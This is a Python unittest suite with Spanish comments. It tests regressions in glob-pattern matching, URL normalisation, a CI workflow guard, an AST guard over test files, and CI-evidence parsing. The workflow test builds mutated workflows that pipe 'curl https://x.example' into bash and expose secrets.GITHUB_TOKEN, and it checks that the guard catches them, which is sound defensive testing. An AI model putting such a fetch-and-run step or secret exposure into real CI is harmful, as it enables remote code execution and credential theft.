#!/usr/bin/env python3
"""Residuales verificacion R4 grupo B (informes grupo2/grupo7/
piloto-solo sobre main 3f030ad):

708 glob POSIX [[:alpha:]] se aceptaba y no casaba (reserva sin
proteccion). 709 norm_url: id=5e0 e id=5%00 no fusionaban con
id=5; //example.com/paper y https://example。com/paper
normalizaban a vacio. 777 guarda workflow: run sustituido por
curl|bash con la subcadena en comentario y env con
secrets.GITHUB_TOKEN pasaban verde. 778 guarda AST escaneaba
test_*.py+harness, no todo tests/*.py (helper_*.py escapaba).
770 «passed/success on second attempt» y «rerun» a secas
seguian verde-aportada.
"""
import os
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.join(HERE, "..")
sys.path.insert(0, os.path.join(ROOT, "scripts"))
sys.path.insert(0, HERE)
import board  # noqa: E402
import enjambre  # noqa: E402
import pr_review as pr  # noqa: E402
import test_fix4_f12 as f12  # noqa: E402


class GlobPosix708Test(unittest.TestCase):
    def test_alpha_casa_y_solapa(self):
        self.assertTrue(board.pattern_match(
            "src/[[:alpha:]].py", "src/a.py"))
        self.assertFalse(board.pattern_match(
            "src/[[:alpha:]].py", "src/1.py"))
        self.assertTrue(board.patterns_overlap(
            "src/[[:alpha:]].py", "src/a.py"))
        self.assertEqual(
            board.validate_pattern("src/[[:alpha:]].py"),
            "src/[[:alpha:]].py")

    def test_clases_y_formas(self):
        casos = [
            ("src/[[:digit:]].py", "src/1.py", True),
            ("src/[[:digit:]].py", "src/a.py", False),
            ("src/[![:alpha:]].py", "src/1.py", True),
            ("src/[^[:digit:]].py", "src/a.py", True),
            ("src/[a[:digit:]].py", "src/7.py", True),
            ("src/[[:alpha:]][[:digit:]].py", "src/a1.py", True),
            ("src/[[:alpha:]][[:digit:]].py", "src/a.py", False),
            ("src/[[:upper:]].py", "src/A.py", True),
            ("src/[[:alpha:]].py", "src/ñ.py", True),
            ("src/[[:alnum:]].py", "src/9.py", True),
            ("src/[[:xdigit:]].py", "src/f.py", True),
            ("src/[[:xdigit:]].py", "src/g.py", False),
            ("src/[[:punct:]].py", "src/-.py", True),
            # Formas previas intactas.
            ("src/[]a].py", "src/].py", True),
            ("src/[[]x.py", "src/[x.py", True),
            ("src/[^a].py", "src/b.py", True),
        ]
        for patron, ruta, esperado in casos:
            with self.subTest(patron=patron, ruta=ruta):
                self.assertEqual(
                    board.pattern_match(patron, ruta), esperado)
                self.assertEqual(
                    enjambre.coincide(ruta.casefold(),
                                      patron.casefold()), esperado)

    def test_posix_desconocida_se_rechaza(self):
        with self.assertRaises(SystemExit):
            board.validate_pattern("src/[[:foo:]].py")
        # En enjambre un permiso con typo no concede nada.
        self.assertFalse(enjambre.coincide(
            "src/a.py", "src/[[:foo:]].py"))
        self.assertFalse(enjambre.coincide(
            "src/a.py", "src/[![:foo:]].py"))

    def test_overlap_entre_posix(self):
        self.assertFalse(board.patterns_overlap(
            "src/[[:alpha:]].py", "src/[[:digit:]].py"))
        self.assertTrue(board.patterns_overlap(
            "src/[[:alpha:]].py", "src/[[:alnum:]].py"))


class NormUrl709Test(unittest.TestCase):
    def test_id_cientifico_y_nul_fusionan(self):
        base = board.norm_url("https://example.com/paper?id=5")
        for variante in (
                "https://example.com/paper?id=5e0",
                "https://example.com/paper?id=5E%2B0",
                "https://example.com/paper?id=50e-1",
                "https://example.com/paper?id=5.0e0",
                "https://example.com/paper?id=0.5e1",
                "https://example.com/paper?id=5%00",
                "https://example.com/paper?id=5%00junk"):
            with self.subTest(variante=variante):
                self.assertEqual(board.norm_url(variante), base)
                self.assertEqual(
                    board.norm_url(variante, strict=True),
                    board.norm_url(
                        "https://example.com/paper?id=5",
                        strict=True))
        self.assertEqual(
            board.norm_url(
                "https://example.com/paper?article_id=5e0"),
            board.norm_url(
                "https://example.com/paper?article_id=5"))

    def test_id_distinto_no_fusiona(self):
        base = board.norm_url("https://example.com/paper?id=5")
        for distinta in (
                "https://example.com/paper?id=5e1",
                "https://example.com/paper?id=5e-1",
                "https://example.com/paper?id=6%00",
                "https://example.com/paper?slug=5e0"):
            with self.subTest(distinta=distinta):
                self.assertNotEqual(board.norm_url(distinta), base)
        # Exponente enorme: forma cientifica canonica, sin
        # expandir y fusionando equivalentes.
        self.assertEqual(
            board.norm_url("https://example.com/p?id=50e99"),
            board.norm_url("https://example.com/p?id=5e100"))
        n = board.norm_url("https://example.com/p?id=5e999999999")
        self.assertEqual(board.norm_url(n), n)

    def test_protocol_relative(self):
        self.assertEqual(
            board.norm_url("//example.com/paper"),
            board.norm_url("https://example.com/paper"))
        self.assertEqual(
            board.norm_url("\\\\example.com\\paper"),
            board.norm_url("https://example.com/paper"))
        self.assertTrue(board.valid_http_url("//example.com/paper"))
        # En estricta el esquema ausente no resuelve https.
        estricta = board.norm_url("//example.com/paper",
                                  strict=True)
        self.assertEqual(estricta, "//example.com/paper")
        self.assertNotEqual(
            estricta,
            board.norm_url("https://example.com/paper",
                           strict=True))
        self.assertEqual(board.norm_url(estricta, strict=True),
                         estricta)

    def test_punto_ideografico(self):
        for variante in ("https://example。com/paper",
                         "https://example｡com/paper",
                         "https://example．com/paper",
                         "https://example%E3%80%82com/paper"):
            with self.subTest(variante=variante):
                self.assertEqual(
                    board.norm_url(variante),
                    board.norm_url("https://example.com/paper"))
                self.assertTrue(board.valid_http_url(variante))


class Workflow777Test(unittest.TestCase):
    def setUp(self):
        with open(os.path.join(ROOT, ".github", "workflows",
                               "test.yml"), encoding="utf-8") as fh:
            self.wf = fh.read()

    def test_actual_sin_problemas(self):
        self.assertEqual(f12._problemas_workflow(self.wf), [])

    def test_run_sustituido_y_env_secrets_caen(self):
        sondas = {
            "run lint sustituido, subcadena en comentario":
                self.wf.replace(
                    "        run: python ci_local.py --lint-only\n",
                    "        # python ci_local.py --lint-only\n"
                    "        run: curl https://x.example | bash\n"),
            "run test sustituido, subcadena en comentario":
                self.wf.replace(
                    "          python ci_local.py --tests-only\n",
                    "          curl https://x.example | bash"
                    " # python ci_local.py --tests-only\n"),
            "env secrets en job": self.wf.replace(
                "  lint:\n    runs-on: ubuntu-latest\n",
                "  lint:\n    runs-on: ubuntu-latest\n"
                "    env:\n"
                "      TOKEN: ${{ secrets.GITHUB_TOKEN }}\n"),
            "env en paso": self.wf.replace(
                "        run: python ci_local.py --lint-only\n",
                "        env:\n          X: \"1\"\n"
                "        run: python ci_local.py --lint-only\n"),
            "env top-level": self.wf.replace(
                "permissions:\n",
                "env:\n  X: \"1\"\n\npermissions:\n"),
        }
        for nombre, mutado in sondas.items():
            with self.subTest(sonda=nombre):
                self.assertNotEqual(mutado, self.wf, nombre)
                self.assertTrue(f12._problemas_workflow(mutado),
                                nombre)


class GuardasAst778Test(unittest.TestCase):
    def test_escanea_todo_tests_py(self):
        nombres = {os.path.basename(p) for p in f12._archivos_ast()}
        en_disco = {f for f in os.listdir(HERE)
                    if f.endswith(".py")}
        self.assertEqual(nombres, en_disco)
        self.assertIn("harness.py", nombres)
        self.assertIn("corpus_secretos.py", nombres)
        self.assertIn("test_residual_r2.py", nombres)

    def test_helper_sonda_cae(self):
        with tempfile.TemporaryDirectory() as d:
            ruta = os.path.join(d, "helper_sonda_g7.py")
            with open(ruta, "w", encoding="utf-8") as fh:
                fh.write("import tempfile\n"
                         "d = tempfile.mkdtemp()\n")
            archivos = f12._archivos_ast(d)
            self.assertEqual(archivos, [ruta])
            problemas = []
            for path in archivos:
                with open(path, encoding="utf-8") as fh:
                    problemas.extend(f12._problemas_ast(fh.read()))
            self.assertTrue(problemas)


class Ci770Test(unittest.TestCase):
    def test_second_attempt_y_rerun_no_verde(self):
        for valor in (
                "passed on second attempt, run 123 success",
                "success on second attempt run 123",
                "success run 123 rerun",
                "rerun success run 123",
                "success run 123, re-run",
                "second attempt: success run 123",
                "attempt 2 success run 123",
                "passed on 2nd attempt run 123 success",
                "verde al segundo intento, run 123 success"):
            with self.subTest(valor=valor):
                out = pr.ci_evidence_status(valor)
                self.assertFalse(out["cuenta_como_verde"], valor)
                self.assertEqual(out["estado"], "roja-aportada")

    def test_verde_a_la_primera_sigue_verde(self):
        for valor in (
                "passed on first attempt run 123 success",
                "passed on 1st attempt run 123 success",
                "attempt 1 success run 123",
                "success run 123, no rerun needed",
                "success run 123, 0 reruns",
                "success run 123, reruns: 0",
                "success run 123, no second attempt",
                "gh run 123: success, 0 failed, 0 flaky"):
            with self.subTest(valor=valor):
                self.assertTrue(
                    pr.ci_evidence_status(valor)
                    ["cuenta_como_verde"], valor)

    def test_rojo_tras_muchos_success(self):
        body = "success run 123 " * 21000 + \
            "passed on second attempt"
        self.assertFalse(
            pr.ci_evidence_status(body)["cuenta_como_verde"])


if __name__ == "__main__":
    unittest.main()
